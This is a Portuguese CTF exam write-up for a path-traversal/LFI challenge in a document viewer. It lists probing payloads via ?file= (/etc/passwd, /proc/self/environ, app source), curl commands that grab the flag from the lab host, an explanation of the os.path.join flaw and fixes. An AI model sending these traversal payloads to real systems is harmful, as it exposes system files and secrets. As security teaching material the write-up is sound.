# mt9 — Dinastia Document Viewer: `?file=` com caminho absoluto → `/flag/flag`

> Resolvido pelo colega em ~5 min. O chall mais fácil do exame: devia ser o primeiro a fazer.

| | |
|---|---|
| Tipo | lfi / traversal |
| Alvo | `http://mt9.chal.deti:8088` |
| CWEs dados | CWE-22 (Path Traversal), CWE-73 (External Control of File Name) |
| Dificuldade | easy-medium (2 solves) |
| Flag | `flag{e5e9bfeef8daeb9f8aa971d38d1fd183}` (do colega; as flags são por aluno) |

## TL;DR (para o exame)

Os documentos abrem com `/view?file=<nome>`. O valor vai direto para `open()`:
`/view?file=/flag/flag` → flag.

## Como reconhecer

- "Documents are opened by name" + `?file=` no URL.
- CWE-73 = o utilizador controla o **nome do ficheiro**; CWE-22 = consegue sair da pasta.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| `?file=<um documento real>` | o documento | baseline |
| `?file=nao-existe.txt` | erro (às vezes com o caminho completo: pasta base!) | é um caminho de ficheiro |
| `?file=./<documento real>` | o mesmo documento | o valor vai direto ao sistema de ficheiros |
| `?file=/etc/passwd` | `root:x:0:0:` | caminhos absolutos aceites → confirmado |
| `?file=../../../../etc/passwd` | `root:x:0:0:` | traversal relativo também |

## Passo a passo

1. Abrir um documento e ver o URL: `/view?file=<nome>`.
2. `?file=/etc/passwd` → confirma.
3. `?file=/flag/flag` → flag. (Se não: `/flag`, `/flag.txt`, `/proc/self/environ`,
   `/proc/self/cwd/app.py` para ver o código e onde está a flag.)

## Payload / exploit final

```bash
curl -s "http://mt9.chal.deti:8088/view?file=/flag/flag" | grep -o 'flag{[^}]*}'
curl -s "http://mt9.chal.deti:8088/view?file=../../../../flag/flag" | grep -o 'flag{[^}]*}'   # se absolutos forem bloqueados
```

## Porque funciona

A app junta o nome à pasta de documentos (`os.path.join(DOCS, file)`) sem verificar o resultado;
com um caminho absoluto o `join` descarta a pasta base, e com `../` sai-se dela.

## Correção

Allowlist de documentos; `os.path.basename()`; ou `realpath` + verificar que fica dentro da pasta
base; a app não deve ter permissão de leitura em `/flag`.

## Becos sem saída / notas

- Nenhum: é rápido. Lição do exame: **fazer primeiro os challs rápidos** (este levou 5 min e foi a
  única flag do colega).

## Notas relacionadas

- [lfi-path-traversal](../../../05-injection/lfi-path-traversal.md) (§0 confirmar)
